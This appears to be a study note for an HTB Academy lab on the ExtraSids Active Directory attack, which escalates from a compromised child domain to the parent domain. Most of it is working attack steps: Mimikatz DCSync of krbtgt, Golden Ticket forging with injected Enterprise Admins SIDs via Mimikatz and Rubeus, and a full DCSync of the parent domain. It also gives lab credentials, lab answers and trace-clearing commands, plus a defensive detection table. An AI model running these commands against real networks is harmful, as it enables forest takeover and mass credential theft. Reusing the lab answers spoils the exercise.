# Child → Parent Trust Attacks (ExtraSids) — Forest Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised a child domain (e.g., Domain Admin) and need to escalate privileges to the parent/root domain (e.g., Enterprise Admins) within the same Active Directory forest.
>
> **FLOW:** EXTRACT CHILD KRBTGT → ENUMERATE CHILD SID & PARENT ENTERPRISE ADMINS SID → FORGE GOLDEN TICKET WITH `/sids` → ACCESS PARENT DOMAIN
>
> **PRIMARY CHECKS:** `lsadump::dcsync /user:krbtgt` → `Get-DomainSID` → `Get-DomainGroup -Domain <parent>`
>
> **GOAL:** Exploit the lack of SID filtering across forest trust boundaries by injecting parent domain privileged SIDs into a forged Kerberos Golden Ticket, achieving complete forest compromise.

---

## 🎯 OBJECTIVE

Execute a Child → Parent trust attack (ExtraSids) to escalate privileges from a compromised child domain to the parent domain. By forging a Golden Ticket for the child domain and appending the parent domain's Enterprise Admins SID to the ticket's SID History, attackers can bypass cross-domain authentication restrictions and gain unrestricted access to parent domain resources, including Domain Controllers.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Import PowerView for cross-domain enumeration
Import-Module .\PowerView.ps1

# 1. Get Child Domain SID
Get-DomainSID

# 2. Get Parent Domain Enterprise Admins SID
Get-DomainGroup -Domain INLANEFREIGHT.LOCAL -Identity "Enterprise Admins" | Select-Object distinguishedname,objectsid
```

## Manual

### KRBTGT Hash Extraction
```powershell
# Execute DCSync from the compromised child domain to get the child KRBTGT hash
mimikatz # lsadump::dcsync /user:LOGISTICS\krbtgt

# Key output to extract:
# Credentials:
#   Hash NTLM: 9d765b482771505cbe97411065964d5f
#   Object Security ID: S-1-5-21-2806153819-209893948-922872689
```

> [!CHECK]  
> **Attack Prerequisites:**
> - **Child Domain Compromise:** Domain Admin (or equivalent) privileges in the child domain.
> - **Forest Boundary:** The attack relies on the absence of SID filtering *within* the same AD forest.
> - **Trust Relationship:** A standard parent-child trust must exist (automatic in AD forests).

---

# 🧭 02 — DECISION TREE

```text
                     CHILD DOMAIN COMPROMISED
                     (e.g., Domain Admin)
                          │
                          ▼
                 Is the target in the same AD Forest?
                    │           │
                   YES          NO (External Trust)
                    │           │
                    ▼           ▼
              Proceed with    SID Filtering likely 
              ExtraSids       enabled. Requires 
              Attack          different vector.
                    │
                    ▼
                 Gather Attack Data:
                 1. Child KRBTGT NTLM Hash
                 2. Child Domain SID
                 3. Parent Enterprise Admins SID
                    │
                    ▼
                 Forge Golden Ticket with /sids parameter
                 (Mimikatz or Rubeus)
                    │
                    ▼
                 Inject Ticket into Memory (/ptt)
                    │
                    ▼
                 Access Parent Domain Resources
                 (e.g., \\parent-dc\c$)
                    │
                    ▼
                 Perform DCSync on Parent Domain
                 → COMPLETE FOREST COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Data Gathering

> [!WHEN]  
> You need to collect the three critical components required to forge the ExtraSids Golden Ticket.

### EXPLOIT
```powershell
# 1. Child KRBTGT Hash (via Mimikatz)
mimikatz # privilege::debug
mimikatz # lsadump::dcsync /user:LOGISTICS\krbtgt
# Extract NTLM hash: 9d765b482771505cbe97411065964d5f

# 2. Child Domain SID (via PowerView)
Get-DomainSID
# Extract: S-1-5-21-2806153819-209893948-922872689

# 3. Parent Enterprise Admins SID (via PowerView cross-domain query)
Get-DomainGroup -Domain INLANEFREIGHT.LOCAL -Identity "Enterprise Admins" | Select-Object objectsid
# Extract: S-1-5-21-3842939050-3880317879-2865463114-519
```

---

## Attack Vector 2 — ExtraSids Golden Ticket Creation

> [!WHEN]  
> You have the required hashes and SIDs, and are ready to forge the ticket and inject it into the current session.

### EXPLOIT — Method A: Mimikatz
```powershell
# Create Golden Ticket with Enterprise Admin privileges injected into SID History
mimikatz # kerberos::golden /user:hacker /domain:LOGISTICS.INLANEFREIGHT.LOCAL /sid:S-1-5-21-2806153819-209893948-922872689 /krbtgt:9d765b482771505cbe97411065964d5f /sids:S-1-5-21-3842939050-3880317879-2865463114-519 /ptt

# Verify ticket is loaded in memory
klist
```

### EXPLOIT — Method B: Rubeus
```powershell
# Rubeus equivalent for Golden Ticket creation with ExtraSids
.\Rubeus.exe golden /rc4:9d765b482771505cbe97411065964d5f /domain:LOGISTICS.INLANEFREIGHT.LOCAL /sid:S-1-5-21-2806153819-209893948-922872689 /sids:S-1-5-21-3842939050-3880317879-2865463114-519 /user:hacker /ptt

# Verify ticket is loaded in memory
klist
```

---

## Attack Vector 3 — Parent Domain Compromise

> [!WHEN]  
> The forged ticket is active in memory, granting Enterprise Admin rights in the parent domain.

### EXPLOIT
```powershell
# 1. Verify access to parent domain controller's C$ share
ls \\academy-ea-dc01.inlanefreight.local\c$

# 2. Perform DCSync against the parent domain to extract all hashes
mimikatz # lsadump::dcsync /user:INLANEFREIGHT\lab_adm /domain:INLANEFREIGHT.LOCAL
# OR dump the entire parent domain:
mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /all
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Environment Setup
- **Target:** Child Domain Admin access via RDP (`htb-student_adm:HTB_@cademy_stdnt_admin!`)

### Question 1: "What is the SID of the child domain?"
```powershell
Get-DomainSID
# OR extract from Mimikatz DCSync "Object Security ID" field
```
> [!SUCCESS]  
> **Answer:** `S-1-5-21-2806153819-209893948-922872689`

### Question 2: "What is the SID of the Enterprise Admins group in the root domain?"
```powershell
Get-DomainGroup -Domain INLANEFREIGHT.LOCAL -Identity "Enterprise Admins" | Select-Object objectsid
```
> [!SUCCESS]  
> **Answer:** `S-1-5-21-3842939050-3880317879-2865463114-519`

### Question 3: "Perform the ExtraSids attack to compromise the parent domain. Submit the contents of the flag.txt file located in the c:\ExtraSids folder."
```powershell
# 1. Forge ticket (using extracted data)
mimikatz # kerberos::golden /user:hacker /domain:LOGISTICS.INLANEFREIGHT.LOCAL /sid:S-1-5-21-2806153819-209893948-922872689 /krbtgt:9d765b482771505cbe97411065964d5f /sids:S-1-5-21-3842939050-3880317879-2865463114-519 /ptt

# 2. Access parent DC and read flag
type \\academy-ea-dc01.inlanefreight.local\c$\ExtraSids\flag.txt
```
> [!SUCCESS]  
> **Answer:** `[Flag contents from c:\ExtraSids\flag.txt]` (e.g., `HTB{...}`)

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Golden Tickets leave artifacts in memory and generate cross-domain authentication logs. Purge tickets and clear traces post-engagement.

### Cleanup Procedures
```powershell
# 1. Purge all Kerberos tickets from the current session
klist purge

# 2. Clear PowerShell history
Remove-Item $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Clear-History

# 3. Delete any downloaded tools or scripts used during the attack
Remove-Item C:\Tools\PowerView.ps1 -Force -ErrorAction SilentlyContinue
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
EXTRASIDS ATTACK WORKFLOW
│
├── 1. COMPROMISE CHILD DOMAIN
│    └── Gain Domain Admin or equivalent in child domain
│
├── 2. GATHER DATA
│    ├── Child KRBTGT NTLM Hash (Mimikatz DCSync)
│    ├── Child Domain SID (Get-DomainSID)
│    └── Parent Enterprise Admins SID (Get-DomainGroup -Domain <parent>)
│
├── 3. FORGE TICKET
│    ├── Mimikatz: kerberos::golden ... /sids:<Parent_EA_SID> /ptt
│    └── Rubeus: golden ... /sids:<Parent_EA_SID> /ptt
│
├── 4. VERIFY & EXPLOIT
│    ├── klist (verify ticket)
│    ├── ls \\<parent-dc>\c$ (verify access)
│    └── lsadump::dcsync /domain:<parent> (extract parent hashes)
│
└── 5. CLEANUP
     └── klist purge → Clear history → Remove artifacts
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Get Child SID** | `Get-DomainSID` |
| **Get Parent EA SID** | `Get-DomainGroup -Domain INLANEFREIGHT.LOCAL -Identity "Enterprise Admins" \| Select objectsid` |
| **Dump Child KRBTGT** | `mimikatz # lsadump::dcsync /user:LOGISTICS\krbtgt` |
| **Mimikatz ExtraSids** | `kerberos::golden /user:hacker /domain:child.local /sid:<child_sid> /krbtgt:2b576acbe6bcfda7294d6bd18041b8fe /sids:<parent_ea_sid> /ptt` |
| **Rubeus ExtraSids** | `.\Rubeus.exe golden /rc4:2b576acbe6bcfda7294d6bd18041b8fe /domain:child.local /sid:<child_sid> /sids:<parent_ea_sid> /user:hacker /ptt` |
| **Verify Ticket** | `klist` |
| **Access Parent Share** | `ls \\<parent-dc>\c$` |
| **DCSync Parent** | `mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /all` |
| **Purge Tickets** | `klist purge` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Golden Ticket Usage** | Event ID 4769 (Kerberos Service Ticket Requested) with unusually long ticket lifetimes (e.g., 10 years) or mismatched PAC signatures. | Monitor for anomalous TGT/TGS request durations. Enforce strict Kerberos policies. |
| **SID History Injection** | Event ID 4769 showing SIDs from a different domain in the ticket's SID History field. | Enable **SID Filtering** on forest trusts (though disabled by default for intra-forest trusts, it can be manually enforced). |
| **Cross-Domain Access** | Event ID 4624 (Logon) Type 3 from a child domain user accessing parent domain resources (e.g., `\\parent-dc\c$`). | Implement strict network segmentation and monitor cross-domain authentication patterns. |
| **KRBTGT Compromise** | Event ID 4794 (Directory Services Restore Mode password set) or unexpected DCSync activity (Event ID 4662). | **Rotate the KRBTGT password twice** immediately upon suspicion of compromise to invalidate all existing Golden Tickets. |
| **Enterprise Admin Usage** | Event ID 4728/4732 (Member added to security-enabled global group) or usage of the Enterprise Admins group. | Restrict Enterprise Admins membership. Use Just-In-Time (JIT) access and Privileged Access Workstations (PAWs). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the trust exists."**
> 
> The vulnerability is **the implicit trust and lack of SID filtering within an Active Directory forest, which allows a compromised child domain administrator to forge authentication tokens that grant unrestricted access to the parent domain and all other child domains.**

> [!TLDR]  
> **1. Compromise child domain → 2. Extract Child KRBTGT, Child SID, and Parent EA SID → 3. Forge Golden Ticket with `/sids` parameter → 4. Inject (`/ptt`) → 5. Access parent DC → 6. Purge tickets.**

> [!WARNING]  
> **This attack grants complete forest compromise.** Once the ExtraSids Golden Ticket is forged and injected, the attacker has the equivalent of Enterprise Admin privileges. Defenders must treat any suspicion of child domain compromise as a potential full-forest breach. The **only** definitive remediation for a suspected Golden Ticket attack is to reset the KRBTGT account password **twice** in the child domain to invalidate the forged ticket's signature.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

